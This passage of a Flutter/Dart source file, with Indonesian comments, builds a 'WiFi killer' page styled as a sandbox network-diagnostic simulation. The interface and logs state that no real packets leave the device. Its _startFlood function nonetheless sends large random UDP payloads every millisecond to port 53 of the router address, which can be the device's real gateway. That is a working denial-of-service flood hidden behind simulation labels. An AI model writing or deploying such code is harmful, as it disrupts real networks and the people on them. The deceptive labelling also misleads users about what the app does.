import 'dart:async';
import 'dart:io';
import 'dart:math';
import 'package:flutter/material.dart';
import 'package:flutter/scheduler.dart' show Ticker;
import 'package:flutter/services.dart';
import 'package:network_info_plus/network_info_plus.dart';
import 'package:permission_handler/permission_handler.dart';

/// Model profil jaringan demo & lokal (padanan DEMO_NETWORKS di index.html)
class _NetworkProfile {
  final String id;
  final String label;
  final String ssid;
  final String ip;
  final String frequency;
  final String band;
  final String channel;
  final String router;
  final int? rssi;
  final int? baseLatency;
  final String security;
  final String bssid;
  final String linkSpeed;
  final String subnet;

  const _NetworkProfile({
    required this.id,
    required this.label,
    required this.ssid,
    required this.ip,
    required this.frequency,
    required this.band,
    required this.channel,
    required this.router,
    required this.rssi,
    required this.baseLatency,
    required this.security,
    required this.bssid,
    required this.linkSpeed,
    required this.subnet,
  });
}

/// Model preset intensitas paket virtual (padanan INTENSITY_PRESETS di index.html)
class _IntensityPreset {
  final String key;
  final String label;
  final int minPps;
  final int maxPps;
  final int minLatBoost;
  final int maxLatBoost;
  final double waveAmp;
  final double particleRate;

  const _IntensityPreset({
    required this.key,
    required this.label,
    required this.minPps,
    required this.maxPps,
    required this.minLatBoost,
    required this.maxLatBoost,
    required this.waveAmp,
    required this.particleRate,
  });
}

/// Item metadata untuk kotak ringkasan di StatusDialog
class _DialogMetaItem {
  final String label;
  final String value;

  const _DialogMetaItem({required this.label, required this.value});
}

/// Entri log aktivitas simulasi
class _LogEntry {
  final String time;
  final String level;
  final String message;

  const _LogEntry({
    required this.time,
    required this.level,
    required this.message,
  });
}

class WifiKillerPage extends StatefulWidget {
  const WifiKillerPage({super.key});

  @override
  State<WifiKillerPage> createState() => _WifiKillerPageState();
}

class _WifiKillerPageState extends State<WifiKillerPage>
    with TickerProviderStateMixin {
  // --- State jaringan utama (tetap kompatibel dengan fungsi asli Dart) ---
  String ssid = "Demo Network";
  String ip = "192.168.1.24";
  String frequency = "2437";
  String routerIp = "192.168.1.1";
  bool isKilling = false;
  Timer? _loopTimer;

  // --- Daftar profil jaringan (padanan DEMO_NETWORKS di index.html) ---
  final List<_NetworkProfile> _networks = [
    const _NetworkProfile(
      id: "demo-24",
      label: "Demo Network",
      ssid: "Demo Network",
      ip: "192.168.1.24",
      frequency: "2437",
      band: "2.4 GHz",
      channel: "Ch 6",
      router: "192.168.1.1",
      rssi: -48,
      baseLatency: 12,
      security: "WPA2-PSK",
      bssid: "A4:2B:8C:••:19:F0",
      linkSpeed: "144 Mbps",
      subnet: "255.255.255.0",
    ),
    const _NetworkProfile(
      id: "studio-5g",
      label: "Studio_5G_Lab",
      ssid: "Studio_5G_Lab",
      ip: "10.0.12.48",
      frequency: "5180",
      band: "5 GHz",
      channel: "Ch 36",
      router: "10.0.12.1",
      rssi: -41,
      baseLatency: 6,
      security: "WPA3-SAE",
      bssid: "D8:47:32:••:7C:04",
      linkSpeed: "866 Mbps",
      subnet: "255.255.255.0",
    ),
    const _NetworkProfile(
      id: "offline",
      label: "Tanpa Gateway",
      ssid: "Offline_Sandbox",
      ip: "169.254.0.12",
      frequency: "-",
      band: "—",
      channel: "—",
      router: "-",
      rssi: null,
      baseLatency: null,
      security: "—",
      bssid: "—",
      linkSpeed: "—",
      subnet: "255.255.0.0",
    ),
  ];

  static const List<_IntensityPreset> _intensityPresets = [
    _IntensityPreset(
      key: "low",
      label: "Ringan",
      minPps: 260,
      maxPps: 420,
      minLatBoost: 28,
      maxLatBoost: 55,
      waveAmp: 0.48,
      particleRate: 7,
    ),
    _IntensityPreset(
      key: "medium",
      label: "Sedang",
      minPps: 780,
      maxPps: 1180,
      minLatBoost: 85,
      maxLatBoost: 145,
      waveAmp: 0.76,
      particleRate: 14,
    ),
    _IntensityPreset(
      key: "high",
      label: "Tinggi",
      minPps: 1650,
      maxPps: 2380,
      minLatBoost: 190,
      maxLatBoost: 310,
      waveAmp: 1.0,
      particleRate: 24,
    ),
  ];

  String _selectedNetworkId = "demo-24";
  String _intensityKey = "medium";
  bool _scanning = false;

  // --- State telemetri virtual, log, animasi, dan toast ---
  final List<_LogEntry> _logs = [];
  final ScrollController _logScroll = ScrollController();
  final TextEditingController _dialController = TextEditingController();
  final Random _rng = Random();

  int _packetsSent = 0;
  int _currentPps = 0;
  int _elapsed = 0;
  int? _latency = 12;
  int? _rssi = -48;
  int _txBatch = 0;

  Timer? _idleJitterTick;
  Timer? _fastTick;
  Timer? _secondTick;
  Timer? _logTick;
  Timer? _scanTimer;
  Timer? _toastTimer;
  String? _toastMessage;

  late final AnimationController _pulse = AnimationController(
    vsync: this,
    duration: const Duration(milliseconds: 900),
    lowerBound: 0.55,
    upperBound: 1.0,
  )..repeat(reverse: true);

  late final AnimationController _scanbar = AnimationController(
    vsync: this,
    duration: const Duration(milliseconds: 1450),
  )..repeat();

  late final AnimationController _shimmer = AnimationController(
    vsync: this,
    duration: const Duration(milliseconds: 1200),
  )..repeat();

  late final AnimationController _spinController = AnimationController(
    vsync: this,
    duration: const Duration(milliseconds: 800),
  );

  _NetworkProfile get _activeNetwork => _networks.firstWhere(
        (n) => n.id == _selectedNetworkId,
        orElse: () => _networks.first,
      );

  _IntensityPreset get _activeIntensity => _intensityPresets.firstWhere(
        (p) => p.key == _intensityKey,
        orElse: () => _intensityPresets[1],
      );

  // --- Palet warna Sketchbook (sama persis dengan index.html) ---
  final Color paper = const Color(0xFFFDFBF7);
  final Color paperCard = Colors.white;
  final Color paperSoft = const Color(0xFFFAF7F0);
  final Color ink = const Color(0xFF1E1B2E);
  final Color inkSoft = const Color(0xFF4B465C);
  final Color inkFaint = const Color(0xFF6E6880);
  final Color violet = const Color(0xFF6D28D9);
  final Color red = const Color(0xFFDC2626);
  final Color amber = const Color(0xFFD97706);

  // Radius hand-drawn meniru --sketch-border-1, --sketch-border-2, --sketch-pill
  final BorderRadius sketchRadiusA = const BorderRadius.only(
    topLeft: Radius.circular(255),
    topRight: Radius.circular(15),
    bottomRight: Radius.circular(225),
    bottomLeft: Radius.circular(15),
  );
  final BorderRadius sketchRadiusB = const BorderRadius.only(
    topLeft: Radius.circular(18),
    topRight: Radius.circular(240),
    bottomRight: Radius.circular(14),
    bottomLeft: Radius.circular(210),
  );
  final BorderRadius sketchRadiusC = const BorderRadius.only(
    topLeft: Radius.circular(255),
    topRight: Radius.circular(25),
    bottomRight: Radius.circular(225),
    bottomLeft: Radius.circular(25),
  );

  int _randInt(int min, int max) => min + _rng.nextInt(max - min + 1);

  String _timeNow() {
    final now = DateTime.now();
    final hh = now.hour.toString().padLeft(2, "0");
    final mm = now.minute.toString().padLeft(2, "0");
    final ss = now.second.toString().padLeft(2, "0");
    return "$hh:$mm:$ss";
  }

  void _pushLog(String level, String msg) {
    if (!mounted) return;
    setState(() {
      _logs.add(_LogEntry(time: _timeNow(), level: level, message: msg));
      if (_logs.length > 80) _logs.removeAt(0);
    });
    WidgetsBinding.instance.addPostFrameCallback((_) {
      if (_logScroll.hasClients) {
        _logScroll.animateTo(
          _logScroll.position.maxScrollExtent,
          duration: const Duration(milliseconds: 220),
          curve: Curves.easeOut,
        );
      }
    });
  }

  void _showToast(String msg) {
    if (!mounted) return;
    setState(() => _toastMessage = msg);
    _toastTimer?.cancel();
    _toastTimer = Timer(const Duration(milliseconds: 2400), () {
      if (mounted) setState(() => _toastMessage = null);
    });
  }

  @override
  void initState() {
    super.initState();
    _applyNetworkProfile(_networks.first, logChange: false);
    _logs.add(_LogEntry(
      time: _timeNow(),
      level: "INFO",
      message: "Sandbox aktif — tidak ada paket jaringan nyata yang dikirim.",
    ));
    _logs.add(_LogEntry(
      time: _timeNow(),
      level: "INFO",
      message:
          'Profil "${_networks.first.ssid}" dimuat (${_networks.first.ip} → ${_networks.first.router}).',
    ));

    // Membaca info WiFi perangkat (fungsi asli tetap dipertahankan)
    _loadWifiInfo();

    // Fluktuasi halus latensi & RSSI saat mode siaga (seperti useEffect di App.tsx)
    _idleJitterTick = Timer.periodic(const Duration(milliseconds: 2400), (_) {
      final isOffline = routerIp == "-" || routerIp == "Error";
      if (!mounted || isKilling || isOffline) return;
      final net = _activeNetwork;
      setState(() {
        if (net.baseLatency != null) {
          _latency = max(2, net.baseLatency! + _randInt(-2, 3));
        }
        if (net.rssi != null) {
          _rssi = net.rssi! + _randInt(-1, 1);
        }
      });
    });

    _secondTick = Timer.periodic(const Duration(seconds: 1), (_) {
      if (mounted && isKilling) {
        setState(() => _elapsed += 1);
      }
    });
  }

  @override
  void dispose() {
    _disposeTelemetry();
    _loopTimer?.cancel();
    _idleJitterTick?.cancel();
    _secondTick?.cancel();
    _scanTimer?.cancel();
    _toastTimer?.cancel();
    _logScroll.dispose();
    _dialController.dispose();
    _pulse.dispose();
    _scanbar.dispose();
    _shimmer.dispose();
    _spinController.dispose();
    super.dispose();
  }

  void _applyNetworkProfile(_NetworkProfile net, {bool logChange = true}) {
    setState(() {
      _selectedNetworkId = net.id;
      ssid = net.ssid;
      ip = net.ip;
      frequency = net.frequency;
      routerIp = net.router;
      _latency = net.baseLatency;
      _rssi = net.rssi;
    });
    if (logChange) {
      if (net.router == "-") {
        _pushLog(
          "WARN",
          'Profil "${net.ssid}" dipilih — Router IP tidak tersedia.',
        );
      } else {
        _pushLog(
          "INFO",
          'Beralih ke "${net.ssid}" (${net.ip} · ${net.frequency} MHz).',
        );
      }
    }
  }

  // --- Fungsi asli pembacaan WiFi perangkat ---
  Future<void> _loadWifiInfo() async {
    final info = NetworkInfo();

    final status = await Permission.locationWhenInUse.request();
    if (!status.isGranted) {
      _showAlert(
        "Permission Denied",
        "Akses lokasi diperlukan untuk membaca info WiFi.",
      );
      return;
    }

    try {
      final name = await info.getWifiName();
      final ipAddr = await info.getWifiIP();
      final gateway = await info.getWifiGatewayIP();

      if (!mounted) return;
      final cleanSsid = (name ?? "-").replaceAll('"', '');
      final cleanIp = ipAddr ?? "-";
      final cleanRouter = gateway ?? "-";

      // Jika perangkat berhasil membaca WiFi nyata, perbarui profil pertama
      if (cleanRouter != "-" && cleanRouter.isNotEmpty) {
        final deviceProfile = _NetworkProfile(
          id: "device-wifi",
          label: cleanSsid == "-" ? "WiFi Perangkat" : cleanSsid,
          ssid: cleanSsid,
          ip: cleanIp,
          frequency: "-",
          band: "2.4/5 GHz",
          channel: "Auto",
          router: cleanRouter,
          rssi: -46,
          baseLatency: 10,
          security: "WPA2-PSK",
          bssid: "A4:2B:8C:••:19:F0",
          linkSpeed: "144 Mbps",
          subnet: "255.255.255.0",
        );
        setState(() {
          _networks[0] = deviceProfile;
          _selectedNetworkId = deviceProfile.id;
          ssid = deviceProfile.ssid;
          ip = deviceProfile.ip;
          routerIp = deviceProfile.router;
          frequency = deviceProfile.frequency;
          _latency = deviceProfile.baseLatency;
          _rssi = deviceProfile.rssi;
        });
      }
    } catch (_) {
      // Tetap gunakan profil default sandbox jika gagal membaca antarmuka hardware
    }
  }

  void _handleSelectNetwork(_NetworkProfile next) {
    if (isKilling || next.id == _selectedNetworkId) return;
    _scanTimer?.cancel();
    setState(() {
      _selectedNetworkId = next.id;
      ssid = next.ssid;
      ip = next.ip;
      frequency = next.frequency;
      routerIp = next.router;
      _packetsSent = 0;
      _currentPps = 0;
      _elapsed = 0;
      _latency = next.baseLatency;
      _rssi = next.rssi;
      _scanning = true;
    });
    _spinController.repeat();

    _scanTimer = Timer(const Duration(milliseconds: 450), () {
      if (!mounted) return;
      _spinController.stop();
      _spinController.reset();
      setState(() => _scanning = false);
      if (next.router == "-") {
        _pushLog(
          "WARN",
          'Profil "${next.ssid}" dipilih — Router IP tidak tersedia.',
        );
      } else {
        _pushLog(
          "INFO",
          'Beralih ke "${next.ssid}" (${next.ip} · ${next.frequency} MHz).',
        );
      }
    });
  }

  void _handleRescan() {
    if (isKilling || _scanning) return;
    _scanTimer?.cancel();
    setState(() => _scanning = true);
    _spinController.repeat();
    _pushLog("INFO", "Memindai ulang informasi jaringan simulasi...");

    _scanTimer = Timer(const Duration(milliseconds: 650), () {
      if (!mounted) return;
      _spinController.stop();
      _spinController.reset();
      final net = _activeNetwork;
      final isOffline = routerIp == "-" || routerIp == "Error";
      setState(() {
        _scanning = false;
        _latency = net.baseLatency != null
            ? max(2, net.baseLatency! + _randInt(-2, 2))
            : null;
        _rssi = net.rssi != null ? net.rssi! + _randInt(-2, 1) : null;
      });
      _pushLog(
        "INFO",
        isOffline
            ? 'Pemindaian selesai — gateway tidak ditemukan pada "${net.ssid}".'
            : 'Pemindaian selesai — terhubung ke "${net.ssid}" (${net.router}).',
      );
    });
  }

  void _handleIntensityChange(String key) {
    if (key == _intensityKey) return;
    setState(() => _intensityKey = key);
    final chosen = _activeIntensity;
    if (isKilling) {
      _pushLog("SIM", "Intensitas simulasi diubah ke ${chosen.label}.");
    }
  }

  void _onFastTick() {
    if (!mounted) return;
    final preset = _activeIntensity;
    final net = _activeNetwork;
    setState(() {
      _currentPps = _randInt(preset.minPps, preset.maxPps);
      _packetsSent += (_currentPps * 0.25).round();
      if (net.baseLatency != null) {
        _latency =
            net.baseLatency! + _randInt(preset.minLatBoost, preset.maxLatBoost);
      }
      if (net.rssi != null) {
        final drop = preset.key == "high"
            ? _randInt(3, 7)
            : preset.key == "medium"
                ? _randInt(2, 5)
                : _randInt(1, 3);
        _rssi = net.rssi! - drop;
      }
    });
  }

  void _onLogTick() {
    final preset = _activeIntensity;
    final net = _activeNetwork;
    _txBatch += 1;
    final batchNo = _txBatch.toString().padLeft(3, '0');
    if (_txBatch % 3 == 0) {
      final simLat =
          (net.baseLatency ?? 10) + _randInt(preset.minLatBoost, preset.maxLatBoost);
      _pushLog(
        "STAT",
        "Latensi virtual ~$simLat ms · profil beban ${preset.label.toLowerCase()} (mock).",
      );
    } else {
      final sample = _randInt(preset.minPps, preset.maxPps);
      _pushLog(
        "TX",
        "Batch #$batchNo · ${_fmtNum(sample)} paket dummy → $routerIp (0 B terkirim).",
      );
    }
  }

  void _showAlert(
    String title,
    String message, {
    List<_DialogMetaItem>? meta,
  }) {
    final isErr = title.contains("Error") || title.contains("Tidak Tersedia");
    final isStop = title.contains("Stopped") || title.contains("Dihentikan");
    final dialogContext = context;
    showDialog(
      context: dialogContext,
      barrierColor: ink.withOpacity(0.45),
      builder: (_) => _StatusDialog(
        title: title,
        message: message,
        isError: isErr,
        isStop: isStop,
        meta: meta,
        onClose: () => Navigator.of(dialogContext, rootNavigator: true).pop(),
      ),
    );
  }

  void _toggleSimulation() {
    if (isKilling) {
      final totalPackets = _packetsSent;
      final totalElapsed = _elapsed;
      _disposeTelemetry();
      _stopFlood();
      setState(() {
        _currentPps = 0;
        _latency = _activeNetwork.baseLatency;
        _rssi = _activeNetwork.rssi;
      });
      _pushLog(
        "SIM",
        "Simulasi dihentikan · ${_fmtNum(totalPackets)} paket virtual (${_fmtDur(totalElapsed)}).",
      );
      _showAlert(
        "Simulasi Dihentikan",
        "Sesi simulasi uji beban WiFi telah dihentikan. Tidak ada paket jaringan nyata yang dikirim keluar perangkat.",
        meta: [
          _DialogMetaItem(
            label: "Paket Virtual",
            value: _fmtNum(totalPackets),
          ),
          _DialogMetaItem(
            label: "Durasi Sesi",
            value: _fmtDur(totalElapsed),
          ),
        ],
      );
      return;
    }

    if (routerIp == "-" || routerIp == "Error") {
      _pushLog("WARN", "Gagal memulai simulasi — Router IP tidak tersedia.");
      _showAlert(
        "Router IP Tidak Tersedia",
        "Simulasi tidak dapat dijalankan karena alamat gateway tidak ditemukan. Pilih profil jaringan demo yang memiliki Router IP aktif.",
      );
      return;
    }

    final preset = _activeIntensity;
    setState(() {
      _packetsSent = 0;
      _elapsed = 0;
      _txBatch = 0;
      _currentPps = _randInt(preset.minPps, preset.maxPps);
    });

    _startFlood();

    if (isKilling) {
      _pushLog(
        "SIM",
        "Memulai simulasi uji beban ke $routerIp · intensitas ${preset.label.toLowerCase()}.",
      );
      _showAlert(
        "Simulasi Dimulai",
        "Simulasi WiFi stress-test sedang berjalan di mode sandbox lokal.\nHentikan secara manual kapan saja.",
        meta: [
          _DialogMetaItem(label: "Target (Mock)", value: routerIp),
          _DialogMetaItem(label: "Intensitas", value: preset.label),
        ],
      );
      _fastTick = Timer.periodic(
        const Duration(milliseconds: 250),
        (_) => _onFastTick(),
      );
      _logTick = Timer.periodic(
        const Duration(milliseconds: 1600),
        (_) => _onLogTick(),
      );
    }
  }

  void _disposeTelemetry() {
    _fastTick?.cancel();
    _fastTick = null;
    _logTick?.cancel();
    _logTick = null;
  }

  String _fmtNum(int n) {
    final s = n.toString();
    if (s.length <= 3) return s;
    return s.replaceAllMapped(
      RegExp(r'(\d)(?=(\d{3})+$)'),
      (m) => '${m[1]}.',
    );
  }

  String _fmtDur(int seconds) {
    final m = seconds ~/ 60;
    final s = seconds % 60;
    return "${m.toString().padLeft(2, '0')}:${s.toString().padLeft(2, '0')}";
  }

  // --- Fungsi asli startFlood & stopFlood ---
  void _startFlood() {
    if (routerIp == "-" || routerIp == "Error") {
      _showAlert(
        "Router IP Tidak Tersedia",
        "Router IP tidak tersedia.",
      );
      return;
    }

    setState(() => isKilling = true);

    const targetPort = 53;
    final List<int> payload =
        List<int>.generate(65495, (_) => Random().nextInt(256));

    _loopTimer = Timer.periodic(const Duration(milliseconds: 1), (_) async {
      try {
        for (int i = 0; i < 2; i++) {
          final socket =
              await RawDatagramSocket.bind(InternetAddress.anyIPv4, 0);
          for (int j = 0; j < 9; j++) {
            socket.send(payload, InternetAddress(routerIp), targetPort);
          }
          socket.close();
        }
      } catch (_) {}
    });
  }

  void _stopFlood() {
    setState(() => isKilling = false);
    _loopTimer?.cancel();
    _loopTimer = null;
  }

  String _getSignalLabel(int? rssiVal) {
    if (rssiVal == null) return "Tidak ada sinyal";
    if (rssiVal >= -50) return "Sangat Kuat";
    if (rssiVal >= -62) return "Kuat";
    if (rssiVal >= -74) return "Cukup";
    return "Lemah";
  }

  int _getSignalBars(int? rssiVal) {
    if (rssiVal == null) return 0;
    if (rssiVal >= -50) return 4;
    if (rssiVal >= -62) return 3;
    if (rssiVal >= -74) return 2;
    return 1;
  }

  // ---------------------------------------------------------------
  // ======================= TAMPILAN (BUILD) ======================
  // Sama persis dengan struktur dan gaya visual index.html
  // ---------------------------------------------------------------
  @override
  Widget build(BuildContext context) {
    final isOffline = routerIp == "-" || routerIp == "Error";
    final width = MediaQuery.of(context).size.width;
    final isDesktop = width >= 1024;
    final isTabletOrLarger = width >= 768;

    return Scaffold(
      backgroundColor: paper,
      body: Stack(
        children: [
          // Latar kertas notebook: garis tepi merah (28px) + grid biru 24px
          Positioned.fill(child: CustomPaint(painter: _NotebookBgPainter())),

          SafeArea(
            child: Column(
              children: [
                // Header sticky di bagian atas
                _buildHeader(isOffline, width >= 640),
                Expanded(
                  child: SingleChildScrollView(
                    child: Center(
                      child: ConstrainedBox(
                        constraints: const BoxConstraints(maxWidth: 1060),
                        child: Padding(
                          padding: EdgeInsets.fromLTRB(
                            width >= 640 ? 24 : 16,
                            width >= 640 ? 32 : 24,
                            width >= 640 ? 24 : 16,
                            48,
                          ),
                          child: Column(
                            crossAxisAlignment: CrossAxisAlignment.start,
                            children: [
                              _buildHeroAndControls(
                                isOffline,
                                isTabletOrLarger,
                                width >= 640,
                              ),
                              const SizedBox(height: 20),
                              _buildWarningBanner(),
                              const SizedBox(height: 24),
                              if (isDesktop)
                                Row(
                                  crossAxisAlignment: CrossAxisAlignment.start,
                                  children: [
                                    Expanded(
                                      flex: 7,
                                      child: _buildLeftColumn(),
                                    ),
                                    const SizedBox(width: 20),
                                    Expanded(
                                      flex: 5,
                                      child: _buildRightColumn(),
                                    ),
                                  ],
                                )
                              else ...[
                                _buildLeftColumn(),
                                const SizedBox(height: 20),
                                _buildRightColumn(),
                              ],
                              const SizedBox(height: 32),
                              _buildFooter(width >= 640),
                            ],
                          ),
                        ),
                      ),
                    ),
                  ),
                ),
              ],
            ),
          ),

          // Toast melayang di bawah layar (padanan toast di App.tsx)
          if (_toastMessage != null)
            Positioned(
              left: 16,
              right: 16,
              bottom: 24,
              child: IgnorePointer(
                child: Center(
                  child: Transform.rotate(
                    angle: -0.017,
                    child: Container(
                      padding: const EdgeInsets.symmetric(
                        horizontal: 16,
                        vertical: 8,
                      ),
                      decoration: BoxDecoration(
                        color: const Color(0xFFFEF9C3),
                        borderRadius: sketchRadiusC,
                        border: Border.all(color: ink, width: 2),
                        boxShadow: [
                          BoxShadow(
                            color: ink,
                            offset: const Offset(3, 3),
                            blurRadius: 0,
                          ),
                        ],
                      ),
                      child: Text(
                        _toastMessage!,
                        textAlign: TextAlign.center,
                        style: TextStyle(
                          fontFamily: 'CourierPrime',
                          package: 'google_fonts',
                          fontSize: 12,
                          fontWeight: FontWeight.bold,
                          color: ink,
                        ),
                      ),
                    ),
                  ),
                ),
              ),
            ),
        ],
      ),
    );
  }

  // Header sticky — padanan <header> di index.html
  Widget _buildHeader(bool isOffline, bool isSm) {
    return Container(
      height: 64,
      decoration: BoxDecoration(
        color: paper.withOpacity(0.92),
      ),
      child: Stack(
        children: [
          Positioned(
            left: 0,
            right: 0,
            bottom: 0,
            child: _DashedLine(
              color: ink.withOpacity(0.25),
              strokeWidth: 2,
              dashWidth: 6,
              dashSpace: 4,
            ),
          ),
          Center(
            child: ConstrainedBox(
              constraints: const BoxConstraints(maxWidth: 1060),
              child: Padding(
                padding: EdgeInsets.symmetric(horizontal: isSm ? 24 : 16),
                child: Row(
                  children: [
                    // Tombol kembali
                    _SketchButton(
                      size: const Size(36, 36),
                      radius: sketchRadiusB,
                      onTap: () {
                        if (Navigator.of(context).canPop()) {
                          Navigator.of(context).pop();
                        } else {
                          _showToast(
                            "Tidak ada halaman sebelumnya pada sesi ini.",
                          );
                        }
                      },
                      child: Icon(Icons.chevron_left, color: ink, size: 20),
                    ),
                    const SizedBox(width: 12),
                    // Logo WiFi kapsul hand-drawn
                    Container(
                      height: 36,
                      width: 36,
                      decoration: BoxDecoration(
                        color: isKilling ? red : violet,
                        borderRadius: const BorderRadius.only(
                          topLeft: Radius.circular(46),
                          topRight: Radius.circular(54),
                          bottomRight: Radius.circular(48),
                          bottomLeft: Radius.circular(52),
                        ),
                        border: Border.all(color: ink, width: 2),
                        boxShadow: [
                          BoxShadow(
                            color: ink,
                            offset: const Offset(2, 2),
                            blurRadius: 0,
                          ),
                        ],
                      ),
                      child: const Icon(
                        Icons.wifi,
                        color: Colors.white,
                        size: 16,
                      ),
                    ),
                    const SizedBox(width: 10),
                    Expanded(
                      child: Column(
                        mainAxisAlignment: MainAxisAlignment.center,
                        crossAxisAlignment: CrossAxisAlignment.start,
                        children: [
                          Text(
                            "WiFi Internal",
                            overflow: TextOverflow.ellipsis,
                            style: TextStyle(
                              fontFamily: 'ArchitectsDaughter',
                              package: 'google_fonts',
                              fontSize: isSm ? 18 : 16,
                              fontWeight: FontWeight.bold,
                              color: ink,
                              height: 1.15,
                            ),
                          ),
                          if (isSm)
                            Text(
                              "SKETCHBOOK DIAGNOSTIC CONSOLE",
                              overflow: TextOverflow.ellipsis,
                              style: TextStyle(
                                fontFamily: 'CourierPrime',
                                package: 'google_fonts',
                                fontSize: 10.5,
                                fontWeight: FontWeight.bold,
                                color: inkFaint,
                                letterSpacing: 1.0,
                              ),
                            ),
                        ],
                      ),
                    ),
                    const SizedBox(width: 8),
                    _StatusBadge(
                      isKilling: isKilling,
                      isOffline: isOffline,
                      pulse: _pulse,
                    ),
                    if (isSm) ...[
                      const SizedBox(width: 8),
                      Transform.rotate(
                        angle: -0.035,
                        child: Container(
                          padding: const EdgeInsets.symmetric(
                            horizontal: 10,
                            vertical: 4,
                          ),
                          decoration: BoxDecoration(
                            color: const Color(0xFFEDE9FE),
                            borderRadius: BorderRadius.circular(6),
                            border: Border.all(color: violet, width: 2),
                            boxShadow: [
                              BoxShadow(
                                color: ink,
                                offset: const Offset(2, 2),
                                blurRadius: 0,
                              ),
                            ],
                          ),
                          child: Row(
                            mainAxisSize: MainAxisSize.min,
                            children: [
                              Icon(
                                Icons.verified_user_outlined,
                                size: 14,
                                color: violet,
                              ),
                              const SizedBox(width: 6),
                              Text(
                                "SIMULATION",
                                style: TextStyle(
                                  fontFamily: 'CourierPrime',
                                  package: 'google_fonts',
                                  fontSize: 10.5,
                                  fontWeight: FontWeight.bold,
                                  color: violet,
                                  letterSpacing: 1.0,
                                ),
                              ),
                            ],
                          ),
                        ),
                      ),
                    ],
                  ],
                ),
              ),
            ),
          ),
        ],
      ),
    );
  }

  // Hero + Dropdown Profil Jaringan Demo + Tombol Pindai Ulang (RefreshCw)
  Widget _buildHeroAndControls(bool isOffline, bool isMd, bool isSm) {
    final titleBlock = Column(
      crossAxisAlignment: CrossAxisAlignment.start,
      children: [
        Row(
          mainAxisSize: MainAxisSize.min,
          children: [
            Icon(Icons.settings_input_antenna, size: 14, color: violet),
            const SizedBox(width: 8),
            Text(
              "DIAGNOSTIK JARINGAN · SKETCHBOOK",
              style: TextStyle(
                fontFamily: 'CourierPrime',
                package: 'google_fonts',
                fontSize: 11.5,
                fontWeight: FontWeight.bold,
                color: violet,
                letterSpacing: 1.4,
              ),
            ),
          ],
        ),
        const SizedBox(height: 4),
        Text(
          "Network Analysis",
          style: TextStyle(
            fontFamily: 'ArchitectsDaughter',
            package: 'google_fonts',
            fontSize: isSm ? 36 : 30,
            fontWeight: FontWeight.bold,
            color: ink,
            height: 1.15,
          ),
        ),
        const SizedBox(height: 4),
        ConstrainedBox(
          constraints: const BoxConstraints(maxWidth: 520),
          child: Text(
            "Simulasi pengujian beban jaringan WiFi lokal dengan telemetri virtual waktu nyata.",
            style: TextStyle(
              fontFamily: 'PatrickHand',
              package: 'google_fonts',
              fontSize: 16,
              color: inkSoft,
              height: 1.5,
            ),
          ),
        ),
      ],
    );

    final selectorControls = Row(
      mainAxisSize: isMd ? MainAxisSize.min : MainAxisSize.max,
      children: [
        if (isMd)
          _buildNetworkDropdownButton(isOffline, isSm)
        else
          Expanded(child: _buildNetworkDropdownButton(isOffline, isSm)),
        const SizedBox(width: 10),
        // Tombol Pindai Ulang (RefreshCw)
        Opacity(
          opacity: (isKilling || _scanning) ? 0.5 : 1.0,
          child: _SketchButton(
            size: const Size(40, 40),
            radius: sketchRadiusB,
            onTap: (isKilling || _scanning) ? null : _handleRescan,
            child: RotationTransition(
              turns: _spinController,
              child: Icon(
                Icons.refresh,
                size: 17,
                color: _scanning ? violet : ink,
              ),
            ),
          ),
        ),
      ],
    );

    if (isMd) {
      return Row(
        crossAxisAlignment: CrossAxisAlignment.end,
        mainAxisAlignment: MainAxisAlignment.spaceBetween,
        children: [
          Expanded(child: titleBlock),
          const SizedBox(width: 16),
          selectorControls,
        ],
      );
    }

    return Column(
      crossAxisAlignment: CrossAxisAlignment.start,
      children: [
        titleBlock,
        const SizedBox(height: 16),
        selectorControls,
      ],
    );
  }

  Widget _buildNetworkDropdownButton(bool isOffline, bool isSm) {
    final net = _activeNetwork;
    return Opacity(
      opacity: isKilling ? 0.5 : 1.0,
      child: PopupMenuButton<_NetworkProfile>(
        enabled: !isKilling,
        onSelected: _handleSelectNetwork,
        offset: const Offset(0, 46),
        color: Colors.white,
        elevation: 0,
        shape: RoundedRectangleBorder(
          borderRadius: sketchRadiusB,
          side: BorderSide(color: ink, width: 2),
        ),
        itemBuilder: (context) {
          return [
            PopupMenuItem<_NetworkProfile>(
              enabled: false,
              height: 30,
              child: Text(
                "PROFIL JARINGAN DEMO",
                style: TextStyle(
                  fontFamily: 'CourierPrime',
                  package: 'google_fonts',
                  fontSize: 10,
                  fontWeight: FontWeight.bold,
                  color: inkFaint,
                  letterSpacing: 1.0,
                ),
              ),
            ),
            ..._networks.map((item) {
              final selected = item.id == _selectedNetworkId;
              final itemOffline = item.router == "-";
              return PopupMenuItem<_NetworkProfile>(
                value: item,
                padding: const EdgeInsets.symmetric(horizontal: 8, vertical: 3),
                child: Container(
                  padding: const EdgeInsets.symmetric(
                    horizontal: 10,
                    vertical: 8,
                  ),
                  decoration: BoxDecoration(
                    color: selected
                        ? const Color(0xFFEDE9FE)
                        : Colors.transparent,
                    borderRadius: BorderRadius.circular(8),
                    border: Border.all(
                      color: selected ? ink : Colors.transparent,
                      width: 1.5,
                    ),
                  ),
                  child: Row(
                    children: [
                      Expanded(
                        child: Column(
                          crossAxisAlignment: CrossAxisAlignment.start,
                          children: [
                            Row(
                              children: [
                                Container(
                                  height: 8,
                                  width: 8,
                                  decoration: BoxDecoration(
                                    color: itemOffline
                                        ? const Color(0xFFFBBF24)
                                        : const Color(0xFF10B981),
                                    shape: BoxShape.circle,
                                    border: Border.all(color: ink, width: 1),
                                  ),
                                ),
                                const SizedBox(width: 8),
                                Flexible(
                                  child: Text(
                                    item.label,
                                    overflow: TextOverflow.ellipsis,
                                    style: TextStyle(
                                      fontFamily: 'CourierPrime',
                                      package: 'google_fonts',
                                      fontSize: 12,
                                      fontWeight: FontWeight.bold,
                                      color: ink,
                                    ),
                                  ),
                                ),
                              ],
                            ),
                            const SizedBox(height: 2),
                            Padding(
                              padding: const EdgeInsets.only(left: 16),
                              child: Text(
                                itemOffline
                                    ? "Router tidak tersedia"
                                    : "${item.router} · ${item.band}",
                                style: TextStyle(
                                  fontFamily: 'CourierPrime',
                                  package: 'google_fonts',
                                  fontSize: 10,
                                  color: inkFaint,
                                ),
                              ),
                            ),
                          ],
                        ),
                      ),
                      if (selected)
                        Icon(Icons.check, size: 16, color: violet),
                    ],
                  ),
                ),
              );
            }),
          ];
        },
        child: Container(
          height: 40,
          constraints: const BoxConstraints(minWidth: 205),
          padding: const EdgeInsets.symmetric(horizontal: 14),
          decoration: BoxDecoration(
            color: Colors.white,
            borderRadius: sketchRadiusA,
            border: Border.all(color: ink, width: 2),
